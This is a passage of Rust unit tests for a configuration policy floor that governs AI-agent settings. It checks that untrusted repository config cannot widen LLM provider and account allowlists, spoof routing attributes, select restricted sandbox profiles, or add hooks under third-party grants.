        let report = apply_policy_floor(&requests, SessionPolicy::UNRESTRICTED);
        let narrowed = row(&report, providers);
        log.line(format!("narrowing providers: {narrowed:?}"));
        assert_eq!(narrowed.effective, Some(SecurityValue::list(["anthropic"])));
        assert_eq!(narrowed.constraint, Constraint::Honoured);
        assert_eq!(
            narrowed.requesting_scope,
            Some(untrusted("repo")),
            "the narrowing came from the untrusted repo scope"
        );
        // An agent-qualified token is inside the bare label it qualifies.
        let narrowed_accounts = row(&report, accounts);
        assert_eq!(
            narrowed_accounts.effective,
            Some(SecurityValue::list(["claude:corp-a-2"]))
        );
        assert_eq!(narrowed_accounts.constraint, Constraint::Honoured);
        assert!(report.violations().is_empty(), "{:?}", report.violations());
        assert!(report.into_result().is_ok());

        // --- 2. Widening against a WORKSPACE restriction to ["anthropic"]: the repo
        // adds "google". The DB workspace layer is trusted (`Configured`).
        let workspace = config_core::InjectedLayer::new(
            config_core::Scope::DbWorkspace,
            serde_json::json!({ "repo": { "llm-policy": {
                "allowed-providers": ["anthropic"],
                "allowed-accounts": ["corp-a-2"],
            } } }),
        );
        let widening_repo = r#"
[repo.llm-policy]
allowed-providers = ["anthropic", "google"]
allowed-accounts = ["corp-a-2", "personal-1"]
"#;
        let (_, requests) = resolve_floor_input("", widening_repo, vec![workspace]);
        let report = apply_policy_floor(&requests, SessionPolicy::UNRESTRICTED);
        let widened = row(&report, providers);
        log.line(format!("widening providers: {widened:?}"));
        // The trusted floor survives: google is not in the effective set.
        assert_eq!(widened.effective, Some(SecurityValue::list(["anthropic"])));
        assert_eq!(
            widened.constraint,
            Constraint::WideningRejected {
                by_scope: "repo".to_string(),
                floor_scopes: vec!["db-workspace".to_string()],
                rejected: vec!["google".to_string()],
            }
        );
        let violations = report.violations();
        log.line(format!("violations: {violations:?}"));
        assert_eq!(
            violations.len(),
            2,
            "providers and accounts: {violations:?}"
        );
        let provider_violation = widened.violation().expect("a policy-floor violation");
        assert_eq!(
            provider_violation.key.dotted(),
            "repo.llm-policy.allowed-providers"
        );
        assert_eq!(provider_violation.scope, "repo");
        let rendered = provider_violation.to_string();
        assert!(
            rendered.contains("repo.llm-policy.allowed-providers")
                && rendered.contains("untrusted repo scope")
                && rendered.contains("db-workspace")
                && rendered.contains("\"google\""),
            "the violation names the key path, the scope origin and the rejected entry: {rendered}"
        );
        let widened_accounts = row(&report, accounts);
        assert_eq!(
            widened_accounts.effective,
            Some(SecurityValue::list(["corp-a-2"]))
        );
        assert_eq!(
            widened_accounts.violation().map(|v| (v.key.dotted(), v.scope, v.rejected)),
            Some((
                "repo.llm-policy.allowed-accounts",
                "repo".to_string(),
                vec!["personal-1".to_string()]
            ))
        );

        // The same widening from an ORG layer, and from the trusted user file:
        // the floor is whatever trusted scope set it.
        let org = config_core::InjectedLayer::new(
            config_core::Scope::DbOrg,
            serde_json::json!({ "repo": { "llm-policy": { "allowed-providers": ["anthropic"] } } }),
        );
        let (_, requests) = resolve_floor_input("", widening_repo, vec![org]);
        let report = apply_policy_floor(&requests, SessionPolicy::UNRESTRICTED);
        assert_eq!(
            row(&report, providers).effective,
            Some(SecurityValue::list(["anthropic"]))
        );
        assert_eq!(
            row(&report, providers).violation().map(|v| v.floor_scopes),
            Some(vec!["db-org".to_string()])
        );

        // Trusted layers intersect with each other too (they are not "widening"
        // anybody, so no violation): org ["anthropic", "openai"] ∩ user ["openai", "google"].
        let org = config_core::InjectedLayer::new(
            config_core::Scope::DbOrg,
            serde_json::json!({ "repo": { "llm-policy": { "allowed-providers": ["anthropic", "openai"] } } }),
        );
        let (_, requests) = resolve_floor_input(
            "[repo.llm-policy]\nallowed-providers = [\"openai\", \"google\"]\n",
            "",
            vec![org],
        );
        let report = apply_policy_floor(&requests, SessionPolicy::UNRESTRICTED);
        let trusted_only = row(&report, providers);
        assert_eq!(
            trusted_only.effective,
            Some(SecurityValue::list(["openai"]))
        );
        assert_eq!(
            trusted_only.constraint,
            Constraint::NarrowedByIntersection {
                scopes: vec!["db-org".to_string(), "user".to_string()]
            }
        );
        assert!(report.violations().is_empty());

        // --- 3. Spoofing the routing attributes from the repo scope.
        let spoofing_repo = r#"
[repo.llm-policy]
classification = "open-source"
organization = "personal-me"
tags = ["oss"]
"#;
        let (resolved, requests) = resolve_floor_input(user, spoofing_repo, Vec::new());
        // Ordinary precedence alone would let the spoof win the merged document.
        assert_eq!(
            resolved.json["repo"]["llm-policy"]["classification"],
            serde_json::json!("open-source")
        );
        let report = apply_policy_floor(&requests, SessionPolicy::UNRESTRICTED);
        for (key, trusted_value) in [
            (
                SecurityCriticalKey::RepoLlmPolicyClassification,
                Some(SecurityValue::text("proprietary")),
            ),
            (
                SecurityCriticalKey::RepoLlmPolicyOrganization,
                Some(SecurityValue::text("company-a")),
            ),
            (SecurityCriticalKey::RepoLlmPolicyTags, None),
        ] {
            let spoofed = row(&report, key);
            log.line(format!("spoof {}: {spoofed:?}", key.dotted()));
            assert_eq!(spoofed.effective, trusted_value, "{}", key.dotted());
            assert_eq!(
                spoofed.constraint,
                Constraint::UntrustedValueIgnored {
                    by_scope: "repo".to_string(),
                    trusted_scope: trusted_value.as_ref().map(|_| "user".to_string()),
                },
                "{}",
                key.dotted()
            );
        }
        // Control: the same attribute from the trusted user scope stands.
        let (_, requests) = resolve_floor_input(user, "", Vec::new());
        let report = apply_policy_floor(&requests, SessionPolicy::UNRESTRICTED);
        let trusted_class = row(&report, SecurityCriticalKey::RepoLlmPolicyClassification);
        assert_eq!(
            trusted_class.effective,
            Some(SecurityValue::text("proprietary"))
        );
        assert_eq!(trusted_class.constraint, Constraint::Honoured);

        // --- 4. Negative control: ordinary keys in the SAME files keep ordinary
        // precedence, with no lattice and no violation.
        let user_with_ordinary = format!("{user}\n[repo.init]\ntask-runner = \"make\"\n");
        let repo_with_ordinary = format!("{narrowing_repo}\n[repo.init]\ntask-runner = \"just\"\n");
        let (resolved, requests) =
            resolve_floor_input(&user_with_ordinary, &repo_with_ordinary, Vec::new());
        assert_eq!(
            classify_key("repo.init.task-runner"),
            KeyClass::OrdinaryPreference
        );
        assert_eq!(
            resolved.json["repo"]["init"]["task-runner"],
            serde_json::json!("just"),
            "the repo scope's ordinary preference wins by precedence"
        );
        let report = apply_policy_floor(&requests, SessionPolicy::UNRESTRICTED);
        assert!(report.violations().is_empty());
        assert!(report.refusals().is_empty());
        assert!(
            report.rows.iter().all(|row| row.key.dotted() != "repo.init.task-runner"),
            "an ordinary key never reaches the floor"
        );
        assert_eq!(
            row(&report, providers).effective,
            Some(SecurityValue::list(["anthropic"]))
        );

        // --- 5. Pins. The user scope pins allowed-providers: a repo override —
        // widening or narrowing — is masked by config-core before the floor sees
        // it, and the floor reports the pinned set. The unpinned sibling key in the
        // same files still narrows.
        let pinned_user = format!("enforced = [\"repo.llm-policy.allowed-providers\"]\n{user}");
        let (resolved, requests) = resolve_floor_input(&pinned_user, widening_repo, Vec::new());
        log.line(format!(
            "pinned: dropped={:?} pinned_by={:?}",
            resolved.provenance.dropped, resolved.provenance.pinned_by
        ));
        assert_eq!(
            resolved
                .provenance
                .pinned_by
                .get("repo.llm-policy.allowed-providers")
                .map(|scope| scope.policy_tag()),
            Some("user")
        );
        assert_eq!(
            resolved
                .provenance
                .dropped
                .get("repo.llm-policy.allowed-providers")
                .map(|dropped| dropped.iter().map(|(s, _)| s.policy_tag()).collect::<Vec<_>>()),
            Some(vec!["repo"]),
            "the repo override was dropped by the pin, visibly"
        );
        let report = apply_policy_floor(&requests, SessionPolicy::UNRESTRICTED);
        let pinned = row(&report, providers);
        assert_eq!(
            pinned.effective,
            Some(SecurityValue::list(["anthropic", "openai"]))
        );
        assert_eq!(pinned.requesting_scope, Some(configured("user")));
        assert_eq!(pinned.constraint, Constraint::Honoured);
        assert_eq!(
            row(&report, accounts).effective,
            Some(SecurityValue::list(["corp-a-2"])),
            "the unpinned key still intersects"
        );
        // A pin also stops a narrowing override (non-overridable means exactly that).
        let (_, requests) = resolve_floor_input(&pinned_user, narrowing_repo, Vec::new());
        let report = apply_policy_floor(&requests, SessionPolicy::UNRESTRICTED);
        assert_eq!(
            row(&report, providers).effective,
            Some(SecurityValue::list(["anthropic", "openai"]))
        );

        // The rejected widening is visible in the floor's typed result under a
        // grant as well; the grant adds no rule of its own for these keys.
        let (_, requests) = resolve_floor_input(user, widening_repo, Vec::new());
        let report = apply_policy_floor(&requests, SessionPolicy::THIRD_PARTY);
        assert_eq!(
            row(&report, providers).effective,
            Some(SecurityValue::list(["anthropic"]))
        );
        assert!(row(&report, providers).violation().is_some());
        log.line("PASS");
    }

    /// The intersection helpers: agent-qualified coverage is one-directional, the
    /// result is deduplicated and ordered, and a hostile list stays linear.
    #[test]
    fn t_policy_token_intersection_is_directional_and_deduplicated() {
        let set = |items: &[&str]| items.iter().map(|s| s.to_string()).collect::<Vec<_>>();
        assert!(policy_token_covered("claude:a", &set(&["a"]), true));
        assert!(!policy_token_covered("a", &set(&["claude:a"]), true));
        assert!(!policy_token_covered("claude:a", &set(&["a"]), false));
        assert!(!policy_token_covered("claude:", &set(&[""]), true));
        let a = set(&["x", "claude:y", "z", "x"]);
        let b = set(&["y", "x"]);
        assert_eq!(
            intersect_policy_token_lists([a.as_slice(), b.as_slice()], true),
            vec!["x", "claude:y"]
        );
        // A qualified token whose bare label survives too adds nothing.
        let c = set(&["y", "claude:y"]);
        assert_eq!(
            intersect_policy_token_lists([c.as_slice(), c.as_slice()], true),
            vec!["y"]
        );
        // Strictness for the intersection lattice is proper-subset with coverage.
        let key = SecurityCriticalKey::RepoLlmPolicyAllowedAccounts;
        assert!(is_stricter(
            key,
            &SecurityValue::list(["claude:a"]),
            &SecurityValue::list(["a"])
        ));
        assert!(!is_stricter(
            key,
            &SecurityValue::list(["a"]),
            &SecurityValue::list(["claude:a"])
        ));
        // Hostile sizes: 40 000 tokens against 40 000 tokens finishes promptly
        // because both sides are hashed.
        let big: Vec<String> = (0..40_000).map(|i| format!("acct-{i}")).collect();
        let started = std::time::Instant::now();
        let out = intersect_policy_token_lists([big.as_slice(), big.as_slice()], true);
        assert_eq!(out.len(), big.len());
        assert!(
            started.elapsed() < std::time::Duration::from_secs(5),
            "intersection must not be quadratic: {:?}",
            started.elapsed()
        );
    }

    /// Department SaaS Connectors M8 (TPWI floor, Sandbox item; Sandbox-Profiles.md,
    /// the M8 note): the floor accepts `third_party_native_minimal_v2` only for the
    /// confinement of an approved connector call that binds a connector credential, and
    /// keeps `_v1` for the session (and for an approved call that binds nothing). Each
    /// confinement's own profile is its positive control; the other is refused, naming
    /// the profile the confinement requires.
    #[test]
    fn t_the_floor_accepts_v2_only_for_an_approved_credential_binding_call() {
        let session = ThirdPartyConfinement::Session;
        let call = ThirdPartyConfinement::ApprovedConnectorCall {
            frozen_binding_count: 1,
        };
        let unbound_call = ThirdPartyConfinement::ApprovedConnectorCall {
            frozen_binding_count: 0,
        };
        for (confinement, required, other) in [
            (
                session,
                THIRD_PARTY_SANDBOX_PROFILE,
                THIRD_PARTY_APPROVED_CALL_SANDBOX_PROFILE,
            ),
            (
                unbound_call,
                THIRD_PARTY_SANDBOX_PROFILE,
                THIRD_PARTY_APPROVED_CALL_SANDBOX_PROFILE,
            ),
            (
                call,
                THIRD_PARTY_APPROVED_CALL_SANDBOX_PROFILE,
                THIRD_PARTY_SANDBOX_PROFILE,
            ),
        ] {
            assert_eq!(confinement.required_sandbox_profile(), required);
            assert_eq!(
                third_party_confinement_profile_floor(confinement, Some(required)),
                Ok(required),
                "{confinement:?}"
            );
            assert_eq!(
                third_party_confinement_profile_floor(confinement, None),
                Ok(required),
                "{confinement:?}: an absent request takes the pin"
            );
            for bad in [
                other,
                "local",
                "disabled",
                "",
                "third_party_native_minimal_v3",
                "Third_Party_Native_Minimal_V2",
            ] {
                let refusal = third_party_confinement_profile_floor(confinement, Some(bad))
                    .expect_err("a different profile must be refused");
                assert_eq!(
                    refusal.kind,
                    FloorRefusalKind::ThirdPartySandboxProfileRequired,
                    "{confinement:?} {bad:?}"
                );
                assert_eq!(refusal.required, Some(format!("`{required}`")));
            }
        }
        // `_v1` itself is unchanged by M8.
        assert_eq!(THIRD_PARTY_SANDBOX_PROFILE, "third_party_native_minimal_v1");
        assert_eq!(
            THIRD_PARTY_APPROVED_CALL_SANDBOX_PROFILE,
            "third_party_native_minimal_v2"
        );
    }

    /// The configured `sandbox.profile` key is the session's and keeps refusing `_v2`
    /// under a grant, whatever scope asks for it: configuration never selects `_v2`.
    #[test]
    fn t_a_configured_v2_is_refused_for_the_session_at_every_scope() {
        for scope in [configured("system"), untrusted("repo"), user_input("flag")] {
            let outcome = evaluate_key(
                &KeyRequest::single(
                    SecurityCriticalKey::SandboxProfile,
                    scope.clone(),
                    SecurityValue::text(THIRD_PARTY_APPROVED_CALL_SANDBOX_PROFILE),
                ),
                SessionPolicy::THIRD_PARTY,
            );
            let refusal = outcome.refusal().unwrap_or_else(|| panic!("{scope:?}: must refuse"));
            assert_eq!(
                refusal.kind,
                FloorRefusalKind::ThirdPartySandboxProfileRequired
            );
            assert_eq!(outcome.effective, None);
        }
    }

    /// SAC-M1: a concrete `agent-config` path classifies by its templated
    /// key, and nothing else under the section does by accident.
    #[test]
    fn t_agent_config_paths_classify_by_their_field() {
        for (path, key) in [
            (
                "agent-config.mcp-servers.issues.command",
                SecurityCriticalKey::AgentConfigMcpServerCommand,
            ),
            (
                "agent-config.mcp-servers.issues.url",
                SecurityCriticalKey::AgentConfigMcpServerUrl,
            ),
            (
                "agent-config.commands.git:summary.prompt",
                SecurityCriticalKey::AgentConfigCommandShellTemplate,
            ),
            ("agent-config.hooks", SecurityCriticalKey::AgentConfigHooks),
            (
                "agent-config.permissions.allow",
                SecurityCriticalKey::AgentConfigPermissionsAllow,
            ),
            ("agent-config.env", SecurityCriticalKey::AgentConfigEnv),
        ] {
            assert_eq!(
                classify_key(path),
                KeyClass::SecurityCritical(key),
                "{path}"
            );
        }
        for ordinary in [
            "agent-config.mcp-servers.issues.args",
            "agent-config.mcp-servers..command",
            "agent-config.mcp-servers.a.b.command",
            "agent-config.commands.review.description",
            "agent-config.commands.review.prompt-file",
            "agent-config.effort",
            "agent-config.skills.x.path",
        ] {
            assert_eq!(
                classify_key(ordinary),
                KeyClass::OrdinaryPreference,
                "{ordinary}"
            );
        }
        // Under a grant the floor refuses an untrusted hook and an
        // invoking-user allow rule, and admits a configured one.
        let refused = |key, scope| {
            apply_policy_floor(
                &[KeyRequest::single(key, scope, SecurityValue::text("x"))],
                SessionPolicy::THIRD_PARTY,
            )
            .first_refusal()
            .map(|refusal| refusal.kind)
        };
        assert_eq!(
            refused(SecurityCriticalKey::AgentConfigHooks, untrusted("repo")),
            Some(FloorRefusalKind::ThirdPartyRepoHookForbidden)
        );
        assert_eq!(
            refused(
                SecurityCriticalKey::AgentConfigPermissionsAllow,
                user_input("command-line")
            ),
            Some(FloorRefusalKind::ThirdPartyRepoAgentConfigForbidden)
        );
        assert_eq!(
            refused(SecurityCriticalKey::AgentConfigEnv, configured("user")),
            None
        );
    }
}
